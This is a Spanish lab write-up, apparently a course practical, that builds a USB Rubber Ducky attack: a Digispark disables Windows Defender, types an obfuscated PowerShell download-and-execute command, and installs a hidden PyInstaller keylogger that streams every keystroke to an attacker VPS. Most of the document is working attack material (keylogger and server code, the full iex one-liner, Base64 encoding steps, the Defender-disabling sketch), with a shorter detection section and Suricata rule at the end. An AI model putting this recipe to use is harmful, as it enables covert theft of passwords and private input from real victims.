---
icon: command
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# RubberDucky + Keylogger

### Índice

* Introducción
  * 1.1. Contexto
  * 1.2. Objetivos didácticos
  * 1.3. Alcance
* Desarrollo de la práctica
  * ARQUITECTURA GENERAL DEL LABORATORIO
    * 2.1. Componentes
  * FUNDAMENTOS TEÓRICOS: TCP/IP Y THREE-WAY HANDSHAKE
    * 3.1. El three-way handshake
    * 3.2. El flag PSH y los ACKs
    * 3.3. Full-duplex
    * 3.4. Aplicación al laboratorio
  * DESARROLLO DEL CLIENTE (CLIENTE.EXE)
    * 4.1. Funcionalidad
    * 4.2. Estructura del código
    * 4.3. Fragmentos clave
    * 4.4. Formato de los eventos
  * DESARROLLO DEL SERVIDOR (SERVER.PY)
    * 5.1. Funcionalidad
    * 5.2. Estructura del código
    * 5.3. Modo --clean
    * 5.4. Fragmentos clave
  * COMPILACIÓN DEL CLIENTE CON PYINSTALLER
    * 6.1. Preparación del entorno de compilación
    * 6.2. Comando de compilación
    * 6.3. Resultado
    * 6.4. Nota sobre falsos positivos
  * PREPARACIÓN DEL VPS
    * 7.1. Copiar cliente.exe al VPS
    * 7.2. Servir los archivos por HTTP
    * 7.3. Abrir el puerto en el firewall
  * CODIFICACIÓN DEL PAYLOAD EN BASE64
    * 8.1. El payload original
    * 8.2. Por qué Base64
    * 8.3. Codificación con UTF-16LE
    * 8.4. Guardar sin newline final
    * 8.5. Subida a Google Drive
    * 8.6. Alternativa: servir el b64.txt desde el VPS
  * DESARROLLO DEL RUBBER DUCKY (DIGISPARK)
    * 9.1. Estructura del sketch
    * 9.2. El problema del layout del teclado
    * 9.3. La tabla de traducción
    * 9.4. Delays críticos
    * 9.5. Fase 0: desactivar Defender
    * 9.6. Fase 1 y 2: abrir cmd y teclear el comando
    * 9.7. Fase 3: limpieza
  * REPRODUCCIÓN PASO A PASO
    * 10.1. Preparación del entorno
    * 10.2. En el VPS
    * 10.3. En otra terminal del VPS (para recibir eventos)
    * 10.4. En la VM Windows
    * 1\. Verificamos la conectividad al VPS:
    * 2\. Añadimos una exclusión de Defender (opcional, si el sketch ya lo desactiva):
    * 10.5. Enchufar el Digispark
    * 10.6. Verificar la ejecución
  * VERIFICACIÓN DE LA CONEXIÓN TCP CON WIRESHARK
    * 11.1. Capturar el tráfico del keylogger
    * 11.2. Analizar el .pcap en Wireshark
    * 11.3. Filtros útiles
    * 11.4. Secuencia esperada
    * 11.5. Análisis didáctico
    * 11.6. Ejercicio complementario: three-way handshake con nc
  * ANÁLISIS DEFENSIVO: CÓMO SE DETECTA
    * 12.1. En el endpoint (Sysmon + Defender)
    * 12.2. En la red
    * 12.3. Lecciones defensivas
* Conclusiones

### Introducción

#### 1.1. Contexto

En esta práctica construimos, paso a paso, un ataque de tipo Rubber Ducky con exfiltración de datos en un laboratorio completamente controlado. La premisa de partida es simple: para poder defender un equipo con criterio, antes tenemos que entender cómo ataca el adversario. El artefacto final es un Digispark ATTiny85 que se hace pasar por un teclado USB: al conectarlo a un equipo Windows, desactiva Windows Defender, teclea un comando de PowerShell que descarga un payload ofuscado en Base64 y lo ejecuta, y ese payload descarga y lanza un cliente keylogger que se comunica con un VPS de laboratorio por TCP enviando en tiempo real todas las pulsaciones del teclado.

#### 1.2. Objetivos didácticos

* Comprender el funcionamiento de la emulación de teclado USB (HID) y cómo se explota como vector de ataque.
* Construir un cliente-servidor con sockets TCP en Python que capture y canalice las pulsaciones del teclado.
* Entender la ofuscación de payloads mediante Base64 y -EncodedCommand.
* Practicar la detección del ataque (Sysmon, Defender y análisis de red con Wireshark, estudiando el three-way handshake de TCP).

#### 1.3. Alcance

* Entorno: laboratorio virtualizado aislado.
* Víctima: VM con Windows 11.
* Atacante: VPS propio (Ubuntu) con IP pública.
* Hardware: Digispark ATTiny85 (emulador de teclado USB).

### Desarrollo de la práctica

#### ARQUITECTURA GENERAL DEL LABORATORIO

```
┌─────────────────────┐       USB (HID)       ┌─────────────────────┐
│  Digispark          │ ────────────────────  │  VM Windows 11      │
│  (Rubber Ducky)     │  teclea comandos      │  (víctima)          │
└─────────────────────┘                       └──────────┬──────────┘
                                                         │
                                                         │ HTTPS (descarga Base64)
                                                         ▼
                                              ┌─────────────────────┐
                                              │  Google Drive       │
                                              │  (b64.txt)          │
                                              └─────────────────────┘
                                                         │
                                                         │ PowerShell decodifica y ejecuta
                                                         ▼
                                              ┌─────────────────────┐
                                              │  VPS Ubuntu         │
                                              │  <IP_PUBLIC>       │
                                              │  ┌───────────────┐  │
                                              │  │ http.server   │  │ ← sirve cliente.exe
                                              │  │ server.py     │  │ ← recibe teclas
                                              │  └───────────────┘  │
                                              └─────────────────────┘
                                                         ▲
                                                         │ TCP 5782
                                                         │ NDJSON
                                                         │
                                              ┌─────────────────────┐
                                              │  cliente.exe        │
                                              │  (en la VM Windows) │
                                              └─────────────────────┘
```

##### 2.1. Componentes

| Componente   | Rol                                                           |
| ------------ | ------------------------------------------------------------- |
| Digispark    | Emula un teclado USB y teclea un comando en la VM Windows.    |
| Google Drive | Aloja el Base64 del payload de descarga.                      |
| VM Windows   | Ejecuta el comando, descarga el cliente y lo lanza.           |
| VPS Ubuntu   | Sirve cliente.exe por HTTP y escucha la conexión del cliente. |
| cliente.exe  | Captura las pulsaciones y las envía por TCP al VPS.           |
| server.py    | Recibe los eventos y los muestra por consola.                 |

_Tabla 1 - Componentes para el ataque_

#### FUNDAMENTOS TEÓRICOS: TCP/IP Y THREE-WAY HANDSHAKE

Antes de describir el ataque, tenemos que entender sobre qué construimos. El cliente y el servidor se comunican por TCP sobre IP. Este apartado resume lo esencial.

##### 3.1. El three-way handshake

TCP es un protocolo orientado a conexión. Antes de intercambiar datos, ambos extremos deben establecer la conexión mediante el three-way handshake:

```
CLIENTE                                     SERVIDOR
   │                                            │
   │  ① [SYN] Seq=x         ───────────────  │
   │                                            │
   │  ②  ──────────── [SYN, ACK] Seq=y, Ack=x+1
   │                                            │
   │  ③ [ACK] Ack=y+1       ───────────────  │
   │                                            │
   │  ══════ conexión establecida ══════        │
```

1. SYN: el cliente quiere conectar. Envía un paquete con el flag SYN y un número de secuencia inicial aleatorio (Seq=x).
2. SYN-ACK: el servidor acepta y responde con SYN + ACK. Confirma el Seq del cliente (Ack=x+1) y propone el suyo (Seq=y).
3. ACK: el cliente confirma el Seq del servidor (Ack=y+1). La conexión queda establecida.

Es el mínimo de paquetes para que ambos extremos estén seguros de que el otro está ahí y de que los números de secuencia están sincronizados.

##### 3.2. El flag PSH y los ACKs

Una vez establecida la conexión, cuando una aplicación envía datos:

* El emisor manda un segmento con PSH + ACK y el payload.
* El receptor responde con un ACK puro (sin payload) para confirmar la recepción.

En el caso del keylogger, cada línea NDJSON ({"kind":"press","value":"h",...}\n) se traduce en:

```
CLIENTE → VPS:  [PSH, ACK]  {"kind":"press","value":"h",...}\n
VPS → CLIENTE:  [ACK]                 ← el kernel confirma
```

El flag PSH (Push) fuerza la entrega inmediata de los datos a la aplicación del otro lado, sin esperar a llenar buffers. Es lo que permite que las pulsaciones se reciban en tiempo real en el VPS.

##### 3.3. Full-duplex

TCP es full-duplex: una vez establecida la conexión, ambos extremos pueden enviar y recibir simultáneamente, cada uno con su propio número de secuencia y su propio buffer. En este laboratorio, el cliente envía y el servidor solo ACKea, pero el canal soportaría tráfico bidireccional sin cambios.

##### 3.4. Aplicación al laboratorio

Cada conexión de cliente.exe al VPS implica:

1. Three-way handshake (SYN, SYN-ACK, ACK).
2. Envío continuo de eventos NDJSON (PSH-ACK).
3. ACKs del VPS.
4. Cierre (FIN-ACK, FIN-ACK, ACK) al terminar.

Todo esto lo podemos observar en Wireshark en el laboratorio, como detallamos en la sección 11.

#### DESARROLLO DEL CLIENTE (CLIENTE.EXE)

El cliente es un script en Python que compilamos a un ejecutable Windows autocontenido.

##### 4.1. Funcionalidad

1. Captura las pulsaciones de teclado del sistema donde corre, usando la librería pynput.
2. Encola los eventos en una queue.Queue thread-safe.
3. Envía los eventos por TCP al servidor en formato NDJSON (una línea JSON por evento terminada en \n).
4. Reconexión automática con backoff exponencial si la conexión cae.
5. Cierre limpio al recibir SIGINT o SIGTERM.

##### 4.2. Estructura del código

El código está dividido en clases con responsabilidades claras:

| Clase           | Responsabilidad                                                                |
| --------------- | ------------------------------------------------------------------------------ |
| Config          | Lee la configuración desde CLI, variables de entorno o un archivo cliente.ini. |
| KeyboardCapture | Envuelve pynput y publica eventos en una cola.                                 |
| TcpSender       | Hilo consumidor que drena la cola y los envía por TCP.                         |
| ClientApp       | Orquesta todo, instala manejadores de señal y cierra limpiamente.              |

_Tabla 2 - Estructura del codigo_

##### 4.3. Fragmentos clave

Captura de teclado:

```python
self._listener = keyboard.Listener(
    on_press=lambda k: self._emit("press", k),
    on_release=lambda k: self._emit("release", k),
)
```

Envío por TCP:

```
for ev in batch:
    line = json.dumps(ev, ensure_ascii=False) + "\n"
    sock.sendall(line.encode("utf-8"))
```

Reconexión con backoff:

```python
except OSError as exc:
    self._log.error("Error de envío: %s. Reconectando…", exc)
    sock = self._connect()
```

##### 4.4. Formato de los eventos

Cada evento es una línea NDJSON:

```
{"kind": "press", "value": "h", "ts": 1759000000.123}
{"kind": "release", "value": "h", "ts": 1759000000.145}
{"kind": "press", "value": "o", "ts": 1759000000.188}
```

Esto permite al servidor reconstruir el flujo de teclado y presentarlo en un formato legible.

Probamos el “client.py” ejecutándolo y desde nuestro VPS estamos a la escucha con el “server.py” para comprobar que recibimos la conexión y que las teclas llegan de forma correcta.

```
python3 server.py --ip 0.0.0.0 --port <PORT_PUBLIC> --clean
```

#### DESARROLLO DEL SERVIDOR (SERVER.PY)

El servidor escucha en un puerto TCP y muestra los eventos recibidos.

##### 5.1. Funcionalidad

1. Escucha en un puerto configurable.
2. Acepta múltiples conexiones concurrentes (un hilo por cliente).
3. Parseo de NDJSON: cada línea se deserializa a un diccionario.
4. Modo --clean: muestra solo el texto tecleado, agrupado por ráfagas.
5. Modo clásico: muestra cada evento con timestamp, IP y valor.

##### 5.2. Estructura del código

| Clase                                      | Responsabilidad                                                 |
| ------------------------------------------ | --------------------------------------------------------------- |
| Config                                     | Lee la configuración desde CLI y variables de entorno.          |
| ConnectionHandler Renderer / CleanRenderer | Un hilo por conexión entrante, lee NDJSON y publica en la cola. |
| TcpServer                                  | Socket principal, accept() en bucle, cierre limpio.             |

_Tabla 3 – Estructura de código de server.py_

##### 5.3. Modo --clean

Con --clean, el servidor transforma el flujo de eventos en texto legible:

* Solo procesa eventos press (los release se ignoran).
* Solo añade caracteres imprimibles.
* Traduce teclas especiales a tokens: \[ENTER], \[TAB], \[WINDOWS], \[SHIFT], \[CTRL], \[ALT]...
* Cierra la línea tras N segundos sin teclas (idle timeout).
* No genera líneas vacías.

Ejemplo de salida:

```
[clean] teclas en vivo (Ctrl+C para salir)
------------------------------------------------------------
[14:22:31] hola mundo
[14:22:48] esto es una prueba
[14:23:05] [WINDOWS]+rcmd[ENTER]
```

##### 5.4. Fragmentos clave

Aceptar conexiones:

```python
conn, addr = self._sock.accept()
h = ConnectionHandler(conn, addr, self._event_queue, self._log)
h.start()
```

Parseo de NDJSON:

```python
while b"\n" in buf:
    line, buf = buf.split(b"\n", 1)
    if not line.strip():
        continue
    self._process_line(line)
```

#### COMPILACIÓN DEL CLIENTE CON PYINSTALLER

Para que el cliente funcione en cualquier Windows sin necesidad de instalar Python ni dependencias, lo compilamos a un ejecutable autocontenido.

##### 6.1. Preparación del entorno de compilación

```
cd C:\Users\<USERNAME>\Desktop\keylogger
python -m venv .venv-build
.\.venv-build\Scripts\Activate.ps1
pip install --upgrade pip
pip install pynput pyinstaller
```

##### 6.2. Comando de compilación

```
pyinstaller --onefile --noconsole --name cliente --clean --noconfirm
client.py
```

| Flag           | Significado                                     |
| -------------- | ----------------------------------------------- |
| --onefile      | Un solo ejecutable, sin dependencias sueltas.   |
| --noconsole    | Sin ventana de consola (equivalente a pythonw). |
| --name cliente | Nombre del ejecutable final.                    |
| --clean        | Limpia builds anteriores.                       |
| --noconfirm    | No pregunta confirmación.                       |

##### 6.3. Resultado

En dist/cliente.exe obtenemos un binario de unos 8-15 MB que lleva embebidos:

* El intérprete CPython.
* Todas las DLLs estándar.
* La librería pynput y sus dependencias.
* El código del cliente.

##### 6.4. Nota sobre falsos positivos

PyInstaller genera binarios que Windows Defender suele marcar como sospechosos (Trojan:Win32/Wacatac.B!ml), sobre todo si:

* El binario tiene hook de teclado (pynput usa SetWindowsHookEx con WH\_KEYBOARD\_LL).
* Abre conexiones TCP salientes a IPs privadas o poco comunes.
* No está firmado digitalmente.

Esto es didáctico: estamos viendo cómo un EDR detecta por comportamiento, no solo por firma. En el laboratorio, añadimos una exclusión para permitir la ejecución.

#### PREPARACIÓN DEL VPS

El VPS actúa como centro de mando del ataque:

* Sirve el archivo cliente.exe por HTTP.
* Sirve el archivo b64.txt con el payload Base64.
* Escucha conexiones TCP entrantes del cliente.

##### 7.1. Copiar cliente.exe al VPS

```
mkdir -p /home/ubuntu/keylogger/dist
# Copiar cliente.exe compilado desde el entorno de build
ls -la /home/ubuntu/keylogger/dist/cliente.exe
```

##### 7.2. Servir los archivos por HTTP

```bash
cd /home/ubuntu/keylogger
sudo python3 -m http.server 5782 --bind 0.0.0.0
```

Esto expone:

```
http://<IP_PUBLIC>:5782/b64.txt
http://< IP_PUBLIC >:5782/dist/cliente.exe
```

##### 7.3. Abrir el puerto en el firewall

```bash
sudo iptables -I INPUT 5 -p tcp --dport 5782 -j ACCEPT
```

En Oracle Cloud, además, tenemos que añadir la Ingress Rule correspondiente en la VCN Security List.

#### CODIFICACIÓN DEL PAYLOAD EN BASE64

Aquí es donde aplicamos ofuscación para evitar problemas con caracteres especiales en la VM Windows y para complicar el análisis superficial.

##### 8.1. El payload original

El payload que queremos ejecutar en la VM Windows es un one-liner de PowerShell:

```powershell
$d=@([Environment]::GetFolderPath('Desktop'),(Join-Path $env:USERPROFILE
'Desktop'),(Join-Path $env:USERPROFILE 'Escritorio'))|?{Test-Path
$_}|select -First 1;$c=Join-Path $d 'noMirarAqui';New-Item -ItemType
Directory -Path $c -Force|Out-Null;$e=Join-Path $c 'cliente.exe';iwr
'http://<IP_PUBLIC>:5782/cliente.exe' -OutFile $e;Unblock-File $e;& $e
```

Qué hace, paso a paso:

1. Detecta el escritorio real del usuario (respetando redirecciones a OneDrive y variantes de idioma).
2. Crea la carpeta noMirarAqui en él.
3. Construye la ruta del ejecutable.
4. Descarga cliente.exe desde el VPS.
5. Lo desbloquea (Unblock-File) para evitar el bloqueo de zona.
6. Lo ejecuta.

##### 8.2. Por qué Base64

* Evita caracteres problemáticos: el comando contiene $, (), \[], |, {}, :, /, ', etc. Al codificarlo, lo convertimos a un conjunto de caracteres limitado a A-Z a-z 0-9 + / =.
* Permite usar -EncodedCommand: PowerShell ofrece este flag específicamente para aceptar comandos codificados en Base64.
* Dificulta el análisis superficial: un humano que vea la cadena no puede leerla directamente.

##### 8.3. Codificación con UTF-16LE

* EncodedCommand espera Base64 de UTF-16LE, no de UTF-8. Este es el error más común. En

PowerShell:

```
$payload = '$d=@([Environment]::GetFolderPath(''Desktop''),...'
$bytes = [System.Text.Encoding]::Unicode.GetBytes($payload)
$b64 = [System.Convert]::ToBase64String($bytes)
```

La codificación ::Unicode es UTF-16LE. El resultado es algo así:

```
JABkAD0AQAAoAFsARQBuAHYAaQByAG8AbgBtAGUAbgB0AF0AOgA6AEcAZQB0AEYAbwBsAGQAZQ
ByAFAAYQB0AGgAKAAnAEQAZQBzAGsAdABvAHAAJwApACwAKABKAG8AaQBuAC0AUABhAHQAaAAg
ACQAZQBuAHYAOgBVAFMARQBSAFAAUgBPAEYASQBMAEUAIAAnAEQAZQBzAGsAdABvAHAAJwApAC
wAKABKAG8AaQBuAC0AUABhAHQAaAAg...
```

##### 8.4. Guardar sin newline final

Es crítico que el archivo b64.txt no tenga salto de línea final:

```
printf '%s' '<BASE64>' > b64.txt
truncate -s -1 b64.txt   # si hubiera newline
```

Un newline final rompería la decodificación.

##### 8.5. Subida a Google Drive

Subimos b64.txt a Drive, lo hacemos público ("Cualquier persona con el enlace"), y obtenemos el ID del archivo. La URL de descarga directa es:

```
https://drive.google.com/uc?export=download&id=1COqwiquFMWthswweBpF68y8DbE
lp37uA
```

{% hint style="info" %}
Nota: Drive a veces interpone una página de confirmación para archivos "sospechosos". Si eso ocurre, tenemos que usar el VPS en lugar de Drive.
{% endhint %}

##### 8.6. Alternativa: servir el b64.txt desde el VPS

Más robusto que Drive:

```
printf '%s' '<BASE64>' > /home/ubuntu/keylogger/b64.txt
# Servido automáticamente por el python3 -m http.server
```

Y en el Digispark usamos http://:5782/b64.txt en lugar de la URL de Drive.

#### DESARROLLO DEL RUBBER DUCKY (DIGISPARK)

El Digispark ATTiny85 lo programamos para presentarse al sistema como un teclado USB y teclear un comando que lanza todo el ataque.

##### 9.1. Estructura del sketch

El sketch tiene cuatro fases:

1. Fase 0: desactivar Windows Defender.
2. Fase 1: abrir cmd.
3. Fase 2: teclear el comando de PowerShell que descarga y ejecuta el payload.
4. Fase 3: cerrar ventanas.

##### 9.2. El problema del layout del teclado

El Digispark envía scancodes US. Si la VM Windows tiene layout español, los caracteres no coinciden. Por ejemplo:

En Arduino Sale en pantalla (ES)

\[ \` | ] + " ¨ : Ñ - ' = ¡

_Tabla 4 - Comparativa de diferencias entre teclados_

Esto obliga a traducir cada carácter del comando al scancode US que produce el carácter correcto en un Windows español.

##### 9.3. La tabla de traducción

A partir de pruebas empíricas, construimos una tabla de conversión. Por ejemplo:

| Carácter deseado (ES)                    |
| ---------------------------------------- |
| " sendKeyStroke(SC\_2, SHIFT)            |
| : sendKeyStroke(SC\_PERIOD, SHIFT)       |
| / sendKeyStroke(SC\_7, SHIFT)            |
| ( sendKeyStroke(SC\_8, SHIFT)            |
| ) sendKeyStroke(SC\_9, SHIFT)            |
| = sendKeyStroke(SC\_0, SHIFT)            |
| \[ sendKeyStroke(SC\_LBRACKET, ALT+CTRL) |
| ] sendKeyStroke(SC\_RBRACKET, ALT+CTRL)  |
| ? sendKeyStroke(SC\_MINUS, SHIFT)        |
| & sendKeyStroke(SC\_6, SHIFT)            |
| - sendKeyStroke(SC\_SLASH, 0)            |
| ' sendKeyStroke(SC\_MINUS, 0)            |

_Tabla 5 - Traducción a Arduino de teclas_

Estas combinaciones las encapsulamos en funciones auxiliares (out\_dquote, out\_colon, out\_lparen, etc.) para que el sketch principal sea legible.

##### 9.4. Delays críticos

Cada sendKeyStroke se separa del siguiente por 90 ms. Cada print también lleva su delay. Esto evita que Windows "pierda" pulsaciones al procesar la cadena.

Además, entre caracteres problemáticos consecutivos (por ejemplo, los dos (( de FromBase64String(() hay delays mayores (200 ms) para asegurar que cada combinación con Shift se procesa completa antes de la siguiente.

##### 9.5. Fase 0: desactivar Defender

El sketch abre Configuración → Seguridad de Windows con Win+S, escribe seguridad, navega con Tab y pulsa Space para desactivar la protección en tiempo real.

```python
DigiKeyboard.sendKeyStroke(KEY_S, MOD_GUI_LEFT);
DigiKeyboard.delay(800);
DigiKeyboard.print("seguridad");
DigiKeyboard.sendKeyStroke(KEY_ENTER);
// ... tabs y enter para llegar al toggle
DigiKeyboard.sendKeyStroke(KEY_SPACE);
```

Por qué es necesario: cliente.exe es un binario de PyInstaller con hook de teclado. Defender lo pone en cuarentena al instante si la protección está activa.

Por qué es didáctico: la desactivación de Defender es una de las primeras señales que un EDR captura. En Sysmon, dispara eventos, y en Defender ATP, alerta directa.

##### 9.6. Fase 1 y 2: abrir cmd y teclear el comando

```python
DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
DigiKeyboard.print("cmd");
DigiKeyboard.sendKeyStroke(KEY_ENTER);
```

Y a continuación, el comando completo, tecleado carácter por carácter:

```powershell
powershell -Command "iex
([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64Str
ing(([System.Text.Encoding]::UTF8.GetString((iwr -UseBasicParsing
'https://drive.google.com/uc?export=download&id=1COqwiquFMWthswweBpF68y8Db
Elp37uA').Content).Trim()))))"
```

Este comando:

1. Descarga el b64.txt de Drive.
2. Convierte los bytes a string UTF-8.
3. Aplica Trim() para limpiar espacios y saltos.
4. Decodifica Base64 (UTF-16LE) a string.
5. Ejecuta el string resultante con iex.

El resultado final es la ejecución del one-liner, que descarga y lanza cliente.exe.

##### 9.7. Fase 3: limpieza

```python
DigiKeyboard.print("exit");
DigiKeyboard.sendKeyStroke(KEY_F4, MOD_ALT_LEFT);  // cierra Seguridad de
Windows
```

#### REPRODUCCIÓN PASO A PASO

##### 10.1. Preparación del entorno

1. VM Windows 11 con layout español.
2. VPS Ubuntu con IP pública \<IP\_PUBLIC>.
3. Digispark flasheado con el sketch.
4. Cuenta de Google Drive para alojar b64.txt.

##### 10.2. En el VPS

```bash
# 1. Crear la carpeta del proyecto
mkdir -p /home/ubuntu/keylogger/dist
cd /home/ubuntu/keylogger
# 2. Copiar cliente.exe compilado (desde el entorno de build)
#    (transferencia por scp, rsync, o como corresponda)
# 3. Verificar que el cliente está accesible
ls -la dist/cliente.exe
# 4. Crear b64.txt con el Base64 del payload (sin newline final)
printf '%s' 'JABkAD0AQAAoAFsARQBu...' > b64.txt
truncate -s -1 b64.txt
# 5. Abrir el puerto en iptables
sudo iptables -I INPUT 5 -p tcp --dport 5782 -j ACCEPT
# 6. Servir HTTP
sudo python3 -m http.server 5782 --bind 0.0.0.0
```

##### 10.3. En otra terminal del VPS (para recibir eventos)

```
cd /home/ubuntu/keylogger
python3 server.py --ip 0.0.0.0 --port 5782 --clean
```

Debe aparecer:

```
[clean] teclas en vivo (Ctrl+C para salir)
------------------------------------------------------------
2026-XX-XX XX:XX:XX | INFO | MainThread | Escuchando en 0.0.0.0:5782
(modo=clean, idle_timeout=5.0s).
```

##### 10.4. En la VM Windows

##### 1. Verificamos la conectividad al VPS:

```
Test-NetConnection -ComputerName <IP_PUBLIC> -Port 5782
# TcpTestSucceeded : True
```

##### 2. Añadimos una exclusión de Defender (opcional, si el sketch ya lo desactiva):

```
Add-MpPreference -ExclusionPath "$env:USERPROFILE\Desktop\noMirarAqui"
```

3. Aseguramos que el layout es español (indicador ESP en la barra de tareas).
4. Cerramos las ventanas abiertas para que el Digispark no interfiera.

##### 10.5. Enchufar el Digispark

1. Enchufamos el Digispark en un puerto USB de datos (no en un hub alimentado).
2. No tocamos nada durante 30-40 segundos.
3. El Digispark hará, en orden:

o Abrir Configuración → Seguridad.

o Desactivar Defender.

o Cerrar la ventana.

o Abrir cmd.

o Teclear el comando de PowerShell.

o Pulsar Enter.

o Esperar 15 s.

o Salir.

##### 10.6. Verificar la ejecución

En la VM Windows:

```powershell
Get-ChildItem "$env:USERPROFILE\Desktop\noMirarAqui" -Force
# Debe contener cliente.exe, cliente.log, ...
Get-Process cliente -ErrorAction SilentlyContinue
```

En el VPS (terminal con server.py):

```
2026-XX-XX XX:XX:XX | INFO | Conn-<ip>:<puerto> | Cliente conectado:
<ip>:<puerto>
[14:22:31] hola mundo
[14:22:48] esto es una prueba
```

Cada línea corresponde a una ráfaga de teclas tecleada en la VM Windows.

#### VERIFICACIÓN DE LA CONEXIÓN TCP CON WIRESHARK

Para observar a bajo nivel qué ocurre en la conexión entre el cliente y el VPS, podemos capturar el tráfico.

##### 11.1. Capturar el tráfico del keylogger

En el VPS:

```bash
sudo tcpdump -i any -n -w keylogger.pcap 'tcp port 5782'
```

Dejamos la captura en marcha mientras se teclea en la VM Windows. Paramos con Ctrl+C.

##### 11.2. Analizar el .pcap en Wireshark

Abrimos el archivo en Wireshark:

```
wireshark keylogger.pcap
```

##### 11.3. Filtros útiles

| Filtro               | Qué muestra                                  |
| -------------------- | -------------------------------------------- |
| tcp.port == 5782     | Todo el tráfico del puerto.                  |
| tcp.flags.syn == 1   | Handshake (SYN y SYN-ACK).                   |
| tcp.flags.fin == 1   | Cierre de conexión.                          |
| tcp.len > 0          | Solo paquetes con payload (sin ACKs vacíos). |
| tcp.flags.reset == 1 | Resets (conexiones cerradas abruptamente).   |
| tcp.stream eq 0      | Una conexión concreta.                       |

_Tabla 6 - Filtros útiles_

##### 11.4. Secuencia esperada

Al conectar el cliente, veremos:

```
1. Cliente → VPS:  [SYN]      Seq=0
2. VPS → Cliente:  [SYN, ACK] Seq=0, Ack=1
3. Cliente → VPS:  [ACK]      Seq=1, Ack=1
```

Al teclear en la VM Windows, por cada línea NDJSON:

```
4. Cliente → VPS:  [PSH, ACK] Seq=1, Ack=1, Len=42
{"kind":"press","value":"h",...}\n
5. VPS → Cliente:  [ACK]      Seq=1, Ack=43
```

Al terminar:

```
6. Cliente → VPS:  [FIN, ACK] Seq=43, Ack=1
7. VPS → Cliente:  [FIN, ACK] Seq=1,  Ack=44
8. Cliente → VPS:  [ACK]      Seq=44, Ack=2
```

##### 11.5. Análisis didáctico

* El three-way handshake aparece tal cual: SYN, SYN-ACK, ACK.
* Cada evento NDJSON es un paquete \[PSH, ACK] con payload en claro.
* El VPS confirma cada payload con un ACK sin datos.
* El cierre es FIN-ACK, FIN-ACK, ACK (four-way termination).

Este análisis es fundamental para entender la detección defensiva: el tráfico del keylogger tiene una firma muy reconocible (conexión persistente, paquetes pequeños, payload JSON en claro).

##### 11.6. Ejercicio complementario: three-way handshake con nc

Para afianzar el concepto, podemos hacer un ejercicio previo con nc:

Terminal 1 (Wireshark):

```bash
sudo wireshark -i lo -f "tcp port 5555" -k
```

Terminal 2 (servidor):

```
nc -l -p 5555   # notese: -p obligatorio en netcat-traditional
```

Terminal 3 (cliente):

```
nc 127.0.0.1 5555
```

Al conectar, Wireshark muestra el handshake completo. Al escribir algo, aparece un \[PSH, ACK] con el texto. Al cerrar con Ctrl+C, aparece el FIN-ACK.

Este ejercicio ayuda a visualizar el mismo mecanismo que usa el keylogger, pero con una herramienta interactiva.

#### ANÁLISIS DEFENSIVO: CÓMO SE DETECTA

Uno de los objetivos centrales de esta práctica es entender cómo se detecta este ataque desde el lado defensivo. Cada paso deja rastro.

##### 12.1. En el endpoint (Sysmon + Defender)

Con Sysmon instalado en la VM Windows (eventos básicos), se registran:

| Event ID | Descripción                         | Se dispara por powershell.exe -Command "iex (...)" con el Base64 en CommandLine. |
| -------- | ----------------------------------- | -------------------------------------------------------------------------------- |
| 1        | ProcessCreate                       | cliente.exe con ParentImage = cmd.exe.                                           |
| 3        | NetworkConnect                      | cliente.exe conectando a \<IP\_PUBLIC>:5782.                                     |
| 3        | NetworkConnect                      | powershell.exe conectando a drive.google.com:443.                                |
| 11       | FileCreate RegistryEvent (SetValue) | cliente.exe creado en Desktop\noMirarAqui.                                       |

_Tabla 7 - Detección de keylogger_

Windows Defender:

* Marca cliente.exe como sospechoso (heurística).
* Registra la desactivación de la protección en tiempo real en el log de eventos.

Patrones clave para detección:

* Uso de -EncodedCommand con Base64 → señal clásica de PowerShell malicioso.
* Descarga y ejecución desde Google Drive → patrón habitual de malware evasivo.
* Ejecutable en Desktop con hook de teclado → comportamiento anómalo.
* Conexión persistente a un único destino con payload NDJSON → exfiltración.

##### 12.2. En la red

Con un IDS (Suricata, Zeek) o simplemente con captura, detectamos:

Firma de tráfico NDJSON en claro:

```
alert tcp any any -> any 5782 (msg:"Posible keylogger - NDJSON en claro";
\
  flow:to_server,established; \
  content:"\"kind\":\"press\""; nocase; \
  sid:1000001; rev:1;)
```

Patrón de tráfico:

* Conexiones persistentes a un único destino.
* Paquetes pequeños (40-60 bytes) con frecuencia irregular (humana).
* Payload textual con estructura JSON repetitiva.

Zeek (conn.log):

* Conexiones duraderas al mismo destino.
* Volumen de bytes muy bajo en comparación con la duración.
* Sin cifrado → payload legible.

##### 12.3. Lecciones defensivas

1. Defender y UAC son barreras reales: la desactivación de Defender es detectable y debería alertar.
2. El layout del teclado como vector: los Rubber Ducky dependen del layout para funcionar. Esto es una firma.
3. -EncodedCommand con Base64 debe tratarse con sospecha.
4. Descarga desde Internet + ejecución es un patrón que un EDR moderno bloquea por defecto.
5. El nombre del proceso es irrelevante: cliente.exe no dice nada. La detección se basa en comportamiento.
6. El tráfico sin cifrar es trivialmente detectable: TLS + token reducirían mucho la detectabilidad por contenido (aunque no por comportamiento en el endpoint).

### Conclusiones

Al llegar al final de la práctica, la sensación que nos queda es que construir un ataque de este tipo es mucho más artesanal de lo que parece. Cada pieza —el keylogger, el servidor que recoge las teclas, la ofuscación del payload y el propio Digispark— existe por una razón concreta, y comprender esa razón ha sido lo más enriquecedor de todo el proceso. Nos ha permitido ver, lentamente y sin humo, cómo se arma un ataque de ingeniería social por hardware y cómo la víctima puede no tener la más mínima referencia de lo que está pasando.

Las mayores dificultades nos las encontramos en los pequeños detalles. Mapear tecla a tecla el comando para que el layout americano del Digispark funcionara sobre el teclado español de la víctima nos llevó más tiempo del previsto, y codificar el payload en Base64 sobre UTF-16LE, con la exigencia de que el archivo no tuviera salto de línea final, nos hizo repetir la codificación más de una vez; precisamente por eso acabamos entendiendo bien por qué fallaban esas cosas.

En lo didáctico, lo más satisfactorio fue observar la mecánica de la conexión en Wireshark: el threeway handshake estableciendo el canal, los paquetes PSH-ACK transportando cada carácter y el FINACK cerrándola, tal y como prometía la teoría. El análisis defensivo también nos dejó claro qué señales delatan al atacante: la desactivación de Defender, un ejecutable sin firma que se conecta de forma persistente a un único destino o un payload codificado que viaja en claro.

